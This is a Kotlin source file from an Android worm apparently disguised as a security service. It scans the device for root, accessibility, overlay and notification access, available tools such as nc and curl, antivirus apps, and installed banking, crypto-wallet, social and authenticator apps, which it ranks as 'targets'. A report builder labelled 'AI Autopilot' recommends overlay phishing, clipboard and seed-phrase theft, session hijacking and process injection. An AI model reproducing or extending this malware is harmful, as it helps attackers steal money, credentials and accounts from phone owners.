package com.android.security.services.worm

import android.content.Context
import android.content.pm.ApplicationInfo
import android.content.pm.PackageInfo
import android.content.pm.PackageManager
import android.os.Build
import android.provider.Settings
import java.io.BufferedReader
import java.io.File
import java.io.InputStreamReader

data class ToolInfo(
    val name: String,
    val path: String,
    val version: String = "",
    val isRootRequired: Boolean = false
)

data class PackageDetail(
    val packageName: String,
    val appName: String,
    val versionName: String,
    val versionCode: Int,
    val isSystemApp: Boolean,
    val isDebuggable: Boolean,
    val requestedPermissions: List<String>,
    val targetSdk: Int,
    val sharedUid: String?,
    val installLocation: Int,
    val firstInstallTime: Long,
    val lastUpdateTime: Long,
    val dataDir: String,
    val category: String
)

data class EnvReport(
    val deviceModel: String,
    val androidVersion: String,
    val sdkLevel: Int,
    val hasRoot: Boolean,
    val rootMethod: String,
    val hasAdb: Boolean,
    val isDebuggable: Boolean,
    val hasAccessibility: Boolean,
    val hasOverlayPermission: Boolean,
    val hasNotificationListener: Boolean,
    val tools: List<ToolInfo>,
    val highValuePackages: List<PackageDetail>,
    val allPackagesCount: Int,
    val availableBinaries: List<String>,
    val writablePaths: List<String>,
    val hasBusybox: Boolean,
    val hasSqlite3: Boolean,
    val hasCurl: Boolean,
    val hasWget: Boolean,
    val hasNmap: Boolean,
    val hasPython: Boolean,
    val hasTermux: Boolean,
    val securityApps: List<String>,
    val timestamp: Long,
    val networkInterfaces: List<String>
)

class EnvironmentScanner(private val ctx: Context) {

    companion object {
        private val CRITICAL_BINS = listOf(
            "su", "busybox", "sqlite3", "curl", "wget", "nmap", "python",
            "python3", "perl", "php", "node", "tcpdump", "nc", "ncat",
            "socat", "iptables", "adb", "straced", "ptrace", "gdb",
            "gdbserver", "frida-server", "frida", "dex2jar", "apktool",
            "zipalign", "jarsigner", "keytool", "openssl", "ssh", "scp",
            "rsync", "git", "am", "pm", "input", "monkey", "dumpsys",
            "service", "content", "settings", "appops", "cmd", "screencap",
            "screenrecord", "getprop", "setprop"
        )

        private val SEARCH_PATHS = listOf(
            "/system/bin", "/system/xbin", "/vendor/bin", "/data/local/tmp",
            "/data/local/bin", "/system/sbin", "/sbin", "/su/bin",
            "/data/data/com.termux/files/usr/bin",
            "/data/data/com.termux/files/usr/bin/applets",
            "/system/app", "/system/priv-app"
        )

        private val SECURITY_APPS = listOf(
            "com.android.security", "com.lookout", "com.symantec",
            "com.eset", "com.kaspersky", "com.avast", "com.avira",
            "com.bitdefender", "com.malwarebytes", "com.norton",
            "com.sophos", "com.trendmicro", "com.avg", "com.mcafee",
            "com.tencent", "com.qihoo", "com.drweb", "com.fsecure",
            "com.gdata", "com.panda", "com.zonealarm",
            "com.google.android.apps.authenticator",
            "com.microsoft.intune", "com.vmware.airwatch",
            "com.blackberry.bbm", "com.mobileiron"
        )

        private val HIGH_VALUE_CATEGORIES = mapOf(
            "banking" to listOf("com.attijariwafabank", "ma.gbp.pocketbank",
                "com.b3g.cih.online", "ma.creditagricole.banke",
                "com.sgma.prod", "com.mysoge.prod", "com.cfgbank",
                "com.paypal", "com.coinbase", "com.binance",
                "com.chase", "com.bankofamerica", "com.wellsfargo",
                "com.citibank", "com.usbank", "com.capitalone"),
            "crypto" to listOf("io.metamask", "com.wallet.crypto.trustapp",
                "com.defi", "com.uniswap", "com.pancakeswap",
                "com.myetherwallet", "com.blockchain", "com.exodus",
                "com.electrum", "com.ledger", "com.trezor"),
            "social" to listOf("com.whatsapp", "com.instagram.android",
                "com.facebook.katana", "com.twitter.android",
                "org.telegram.messenger", "com.discord", "com.snapchat.android",
                "com.zhiliaoapp.musically", "com.signal"),
            "messaging" to listOf("com.google.android.gm", "com.microsoft.office.outlook",
                "com.android.messaging", "com.google.android.apps.messaging",
                "com.viber", "com.imo.android", "com.imoim"),
            "vpn" to listOf("com.windscribe", "com.nordvpn", "com.expressvpn",
                "com.wireguard", "org.openvpn", "net.openvpn"),
            "authenticator" to listOf("com.google.android.apps.authenticator",
                "com.authy", "com.microsoft.authenticator",
                "com.lastpass.authenticator", "com.duo")
        )
    }

    fun fullScan(): EnvReport {
        val hasRoot = checkRoot()
        return EnvReport(
            deviceModel = "${Build.MANUFACTURER} ${Build.MODEL}",
            androidVersion = Build.VERSION.RELEASE,
            sdkLevel = Build.VERSION.SDK_INT,
            hasRoot = hasRoot,
            rootMethod = detectRootMethod(),
            hasAdb = checkAdb(),
            isDebuggable = checkDebuggable(),
            hasAccessibility = checkAccessibility(),
            hasOverlayPermission = checkOverlay(),
            hasNotificationListener = checkNotificationListener(),
            tools = if (hasRoot) scanTools() else emptyList(),
            highValuePackages = scanHighValuePackages(),
            allPackagesCount = countAllPackages(),
            availableBinaries = scanBinaries(),
            writablePaths = scanWritablePaths(),
            hasBusybox = findBinary("busybox") != null,
            hasSqlite3 = findBinary("sqlite3") != null,
            hasCurl = findBinary("curl") != null,
            hasWget = findBinary("wget") != null,
            hasNmap = findBinary("nmap") != null,
            hasPython = findBinary("python") != null || findBinary("python3") != null,
            hasTermux = checkTermux(),
            securityApps = scanSecurityApps(),
            timestamp = System.currentTimeMillis(),
            networkInterfaces = scanNetworkInterfaces()
        )
    }

    fun scanHighValuePackages(): List<PackageDetail> {
        val results = mutableListOf<PackageDetail>()
        try {
            val pm = ctx.packageManager
            val installed = pm.getInstalledApplications(PackageManager.GET_META_DATA)
            for (app in installed) {
                try {
                    val pkg = app.packageName
                    if (pkg == ctx.packageName) continue
                    val pInfo = try { pm.getPackageInfo(pkg, PackageManager.GET_PERMISSIONS) } catch (_: Exception) { null } ?: continue
                    val perms = pInfo.requestedPermissions?.toList() ?: emptyList()
                    val category = categorizePackage(pkg, pm.getApplicationLabel(app).toString(), perms)
                    if (category == "ignore") continue
                    results.add(PackageDetail(
                        packageName = pkg,
                        appName = pm.getApplicationLabel(app).toString(),
                        versionName = pInfo.versionName ?: "",
                        versionCode = pInfo.versionCode,
                        isSystemApp = (app.flags and ApplicationInfo.FLAG_SYSTEM) != 0,
                        isDebuggable = (app.flags and ApplicationInfo.FLAG_DEBUGGABLE) != 0,
                        requestedPermissions = perms,
                        targetSdk = app.targetSdkVersion,
                        sharedUid = pInfo.sharedUserId,
                        installLocation = pInfo.installLocation,
                        firstInstallTime = pInfo.firstInstallTime,
                        lastUpdateTime = pInfo.lastUpdateTime,
                        dataDir = app.dataDir ?: "/data/data/$pkg",
                        category = category
                    ))
                } catch (_: Exception) {}
            }
        } catch (_: Exception) {}
        return results.sortedByDescending { categoryScore(it.category) }
    }

    private fun categorizePackage(pkg: String, name: String, perms: List<String>): String {
        val lower = "$pkg $name".lowercase()
        for ((cat, pkgs) in HIGH_VALUE_CATEGORIES) {
            if (pkgs.any { lower.contains(it) }) return cat
        }
        if (pkg.startsWith("com.android.") || pkg.startsWith("com.google.") || pkg.startsWith("android.")) {
            return "ignore"
        }
        val hasSms = perms.any { it.contains("READ_SMS") || it.contains("RECEIVE_SMS") }
        val hasContacts = perms.any { it.contains("READ_CONTACTS") }
        val hasLocation = perms.any { it.contains("ACCESS_FINE_LOCATION") }
        val hasCamera = perms.any { it.contains("CAMERA") }
        val hasNfc = perms.any { it.contains("NFC") }
        return when {
            hasSms && hasContacts && hasLocation -> "sensitive"
            hasSms && hasContacts -> "communication"
            hasCamera && hasLocation -> "media"
            hasNfc -> "payment"
            else -> "standard"
        }
    }

    private fun categoryScore(cat: String): Int = when (cat) {
        "banking" -> 100; "crypto" -> 95; "social" -> 80; "messaging" -> 70
        "authenticator" -> 90; "vpn" -> 60; "sensitive" -> 50; "communication" -> 40
        "media" -> 30; "payment" -> 50; "standard" -> 10; else -> 0
    }

    fun scanTools(): List<ToolInfo> {
        val tools = mutableListOf<ToolInfo>()
        for (tool in CRITICAL_BINS) {
            val path = findBinary(tool)
            if (path != null) {
                val version = try {
                    val proc = Runtime.getRuntime().exec("$path --version 2>/dev/null || $path -v 2>/dev/null")
                    proc.inputStream.bufferedReader().readLine()?.take(80) ?: ""
                } catch (_: Exception) { "" }
                tools.add(ToolInfo(tool, path, version, tool == "su"))
            }
        }
        return tools
    }

    fun scanBinaries(): List<String> {
        val found = mutableSetOf<String>()
        for (path in SEARCH_PATHS) {
            try {
                val dir = File(path)
                if (dir.exists() && dir.isDirectory) {
                    dir.listFiles()?.forEach { f ->
                        if (f.isFile && f.canExecute()) {
                            found.add("$path/${f.name}")
                        }
                    }
                }
            } catch (_: Exception) {}
        }
        return found.sorted()
    }

    fun findBinary(name: String): String? {
        for (path in SEARCH_PATHS) {
            val f = File(path, name)
            if (f.exists() && f.canExecute()) return f.absolutePath
        }
        return try {
            val proc = Runtime.getRuntime().exec(arrayOf("which", name))
            val line = proc.inputStream.bufferedReader().readLine()
            if (line != null && line.isNotBlank()) line.trim() else null
        } catch (_: Exception) { null }
    }

    fun scanWritablePaths(): List<String> {
        val writable = mutableListOf<String>()
        val candidates = listOf(
            ctx.filesDir.absolutePath,
            ctx.cacheDir.absolutePath,
            ctx.getExternalFilesDir(null)?.absolutePath ?: "",
            "/data/local/tmp",
            "/sdcard",
            "/storage/emulated/0",
            ctx.getDir("native", 0).absolutePath
        )
        for (path in candidates) {
            if (path.isBlank()) continue
            try {
                val f = File(path)
                if (f.exists() && f.canWrite()) writable.add(path)
            } catch (_: Exception) {}
        }
        return writable
    }

    fun checkRoot(): Boolean {
        return try {
            val paths = listOf(
                "/system/app/Superuser.apk", "/sbin/su", "/system/bin/su",
                "/system/xbin/su", "/data/local/xbin/su", "/data/local/bin/su",
                "/system/sd/xbin/su", "/system/bin/failsafe/su",
                "/data/local/su", "/su/bin/su", "/magisk", "/sbin/magisk"
            )
            if (paths.any { File(it).exists() }) return true
            val proc = Runtime.getRuntime().exec(arrayOf("su", "-c", "id"))
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            val line = reader.readLine()
            proc.destroy()
            line != null && line.contains("uid=0")
        } catch (_: Exception) { false }
    }

    private fun detectRootMethod(): String {
        if (File("/sbin/magisk").exists() || File("/magisk").exists()) return "Magisk"
        if (File("/system/xbin/su").exists()) return "SuperSU"
        if (File("/system/app/Superuser.apk").exists()) return "Superuser"
        if (findBinary("su") != null) return "Unknown (su found)"
        return "None"
    }

    private fun checkAdb(): Boolean {
        return try {
            Settings.Global.getInt(ctx.contentResolver, Settings.Global.ADB_ENABLED, 0) == 1
        } catch (_: Exception) { false }
    }

    private fun checkDebuggable(): Boolean {
        return try {
            (ctx.applicationInfo.flags and ApplicationInfo.FLAG_DEBUGGABLE) != 0
        } catch (_: Exception) { false }
    }

    private fun checkAccessibility(): Boolean {
        return com.android.security.services.accessibility.AccessibilityHelper.isRunning
    }

    private fun checkOverlay(): Boolean {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            Settings.canDrawOverlays(ctx)
        } else true
    }

    private fun checkNotificationListener(): Boolean {
        return com.android.security.services.service.NotifService.isListenerEnabled(ctx)
    }

    private fun checkTermux(): Boolean {
        return try {
            ctx.packageManager.getPackageInfo("com.termux", 0)
            true
        } catch (_: Exception) { false }
    }

    private fun countAllPackages(): Int {
        return try {
            ctx.packageManager.getInstalledApplications(0).size
        } catch (_: Exception) { 0 }
    }

    private fun scanSecurityApps(): List<String> {
        val found = mutableListOf<String>()
        try {
            val installed = ctx.packageManager.getInstalledApplications(0).map { it.packageName }.toSet()
            for (app in SECURITY_APPS) {
                if (app in installed) {
                    try {
                        val name = ctx.packageManager.getApplicationLabel(
                            ctx.packageManager.getApplicationInfo(app, 0)
                        ).toString()
                        found.add("$name ($app)")
                    } catch (_: Exception) {
                        found.add(app)
                    }
                }
            }
        } catch (_: Exception) {}
        return found
    }

    private fun scanNetworkInterfaces(): List<String> {
        val interfaces = mutableListOf<String>()
        try {
            val proc = Runtime.getRuntime().exec("cat /proc/net/dev 2>/dev/null || ip link 2>/dev/null")
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            var line = reader.readLine()
            while (line != null) {
                val iface = line.trim().split(":").firstOrNull()?.trim()
                if (iface != null && iface.isNotBlank() && !iface.startsWith("Inter") && !iface.startsWith("face")) {
                    interfaces.add(iface)
                }
                line = reader.readLine()
            }
            proc.destroy()
        } catch (_: Exception) {}
        return interfaces.filter { it.isNotBlank() }.distinct()
    }

    fun buildEnvReport(report: EnvReport): String {
        return buildString {
            appendLine(":satellite: **Environment Scan Report**")
            appendLine("```")
            appendLine("Device: ${report.deviceModel}")
            appendLine("Android: ${report.androidVersion} (SDK ${report.sdkLevel})")
            appendLine("")
            appendLine("── Security Status ──")
            appendLine("Root: ${if (report.hasRoot) "YES (${report.rootMethod})" else "NO"}")
            appendLine("ADB: ${if (report.hasAdb) "ENABLED" else "DISABLED"}")
            appendLine("Debuggable: ${if (report.isDebuggable) "YES" else "NO"}")
            appendLine("Accessibility: ${if (report.hasAccessibility) "CONNECTED" else "NOT CONNECTED"}")
            appendLine("Overlay: ${if (report.hasOverlayPermission) "GRANTED" else "NOT GRANTED"}")
            appendLine("Notif Listener: ${if (report.hasNotificationListener) "ENABLED" else "DISABLED"}")
            appendLine("")
            appendLine("── Available Tools ──")
            appendLine("Busybox: ${if (report.hasBusybox) "YES" else "NO"}")
            appendLine("SQLite3: ${if (report.hasSqlite3) "YES" else "NO"}")
            appendLine("cURL: ${if (report.hasCurl) "YES" else "NO"}")
            appendLine("wget: ${if (report.hasWget) "YES" else "NO"}")
            appendLine("Nmap: ${if (report.hasNmap) "YES" else "NO"}")
            appendLine("Python: ${if (report.hasPython) "YES" else "NO"}")
            appendLine("Termux: ${if (report.hasTermux) "YES" else "NO"}")
            if (report.tools.isNotEmpty()) {
                appendLine("")
                appendLine("── Detailed Tools ──")
                for (t in report.tools.take(15)) {
                    appendLine("  ${t.name} @ ${t.path}")
                    if (t.version.isNotBlank()) appendLine("    v${t.version.take(60)}")
                }
                if (report.tools.size > 15) appendLine("  ... and ${report.tools.size - 15} more")
            }
            appendLine("")
            appendLine("── High-Value Packages ──")
            for (pkg in report.highValuePackages.take(10)) {
                val dbg = if (pkg.isDebuggable) " [DEBUGGABLE]" else ""
                appendLine("  [${pkg.category}] ${pkg.appName}$dbg")
                appendLine("    ${pkg.packageName} v${pkg.versionName}")
            }
            if (report.highValuePackages.size > 10) {
                appendLine("  ... and ${report.highValuePackages.size - 10} more targets")
            }
            appendLine("")
            appendLine("── Security Software Detected ──")
            if (report.securityApps.isEmpty()) {
                appendLine("  None detected")
            } else {
                for (app in report.securityApps) {
                    appendLine("  ${app}")
                }
            }
            appendLine("")
            appendLine("── Network Interfaces ──")
            for (iface in report.networkInterfaces) {
                appendLine("  $iface")
            }
            appendLine("")
            appendLine("Writable paths: ${report.writablePaths.size}")
            appendLine("Total packages: ${report.allPackagesCount}")
            appendLine("```")
        }
    }

    fun buildPocReport(report: EnvReport, wormState: WormState, injectableTargets: Int): String {
        val attackVectors = mutableListOf<String>()
        if (report.hasRoot) {
            attackVectors.add(":skull: **Root access** — full process injection, APK backdooring, system partition write")
            if (report.hasBusybox) attackVectors.add(":tools: **Busybox** — advanced shell capabilities")
            if (report.hasSqlite3) attackVectors.add(":file_folder: **SQLite3** — direct database extraction")
            attackVectors.add(":bomb: **ptrace injection** — inject code into any running process")
        }
        if (report.hasAccessibility) {
            attackVectors.add(":eye: **AccessibilityService** — keylogging, UI automation, screen reading")
        }
        if (report.hasOverlayPermission) {
            attackVectors.add(":window: **Overlay permission** — phishing overlays on any app")
        }
        if (report.hasNotificationListener) {
            attackVectors.add(":bell: **Notification listener** — OTP/interceptor, notification capture")
        }
        if (report.hasAdb && report.isDebuggable) {
            attackVectors.add(":electric_plug: **ADB + Debuggable** — run-as, backup injection")
        }
        if (report.hasTermux) {
            attackVectors.add(":computer: **Termux** — full Linux environment, package installation")
        }
        if (report.hasPython) {
            attackVectors.add(":snake: **Python** — scripting, automation, exploit execution")
        }
        if (report.hasCurl || report.hasWget) {
            attackVectors.add(":globe_with_meridians: **HTTP tools** — payload download, C2 comms")
        }

        val highValuePkgs = report.highValuePackages
        val bankingPkgs = highValuePkgs.filter { it.category == "banking" }
        val cryptoPkgs = highValuePkgs.filter { it.category == "crypto" }
        val socialPkgs = highValuePkgs.filter { it.category == "social" }
        val debuggablePkgs = highValuePkgs.filter { it.isDebuggable }

        val recommendedActions = mutableListOf<String>()
        if (bankingPkgs.isNotEmpty()) {
            recommendedActions.add("1. **Banking injection**: ${bankingPkgs.size} banking apps — overlay phishing + accessibility data extract")
        }
        if (cryptoPkgs.isNotEmpty()) {
            recommendedActions.add("2. **Crypto theft**: ${cryptoPkgs.size} crypto wallets — clipboard hijack + seed phrase overlay")
        }
        if (socialPkgs.isNotEmpty()) {
            recommendedActions.add("3. **Social account takeover**: ${socialPkgs.size} social apps — token theft + session hijack")
        }
        if (debuggablePkgs.isNotEmpty()) {
            recommendedActions.add("4. **Debuggable app injection**: ${debuggablePkgs.size} apps — run-as data extraction")
        }
        if (report.hasRoot) {
            recommendedActions.add("5. **Process injection**: inject into ${bankingPkgs.size + cryptoPkgs.size} high-value processes")
        }
        if (attackVectors.isNotEmpty()) {
            recommendedActions.add("6. **Multi-vector attack**: combine ${attackVectors.size} available vectors")
        }

        return buildString {
            appendLine(":robot: **AI Autopilot — POC Report**")
            appendLine("```")
            appendLine("Worm state: $wormState")
            appendLine("Device: ${report.deviceModel} (${report.androidVersion})")
            appendLine("Injectable targets: $injectableTargets")
            appendLine("```")
            appendLine("")
            appendLine("**Attack Vectors Available:**")
            for (v in attackVectors) {
                appendLine(v)
            }
            appendLine("")
            appendLine("**Targets Identified:**")
            appendLine("- Banking apps: ${bankingPkgs.size}")
            appendLine("- Crypto wallets: ${cryptoPkgs.size}")
            appendLine("- Social media: ${socialPkgs.size}")
            appendLine("- Debuggable apps: ${debuggablePkgs.size}")
            appendLine("- All high-value: ${highValuePkgs.size}")
            appendLine("")
            appendLine("**Recommended Strategy:**")
            for (r in recommendedActions) {
                appendLine(r)
            }
            if (!report.hasRoot && !report.hasAccessibility) {
                appendLine("")
                appendLine(":warning: **Limited attack surface** — recommend enabling AccessibilityService")
            }
        }
    }
}
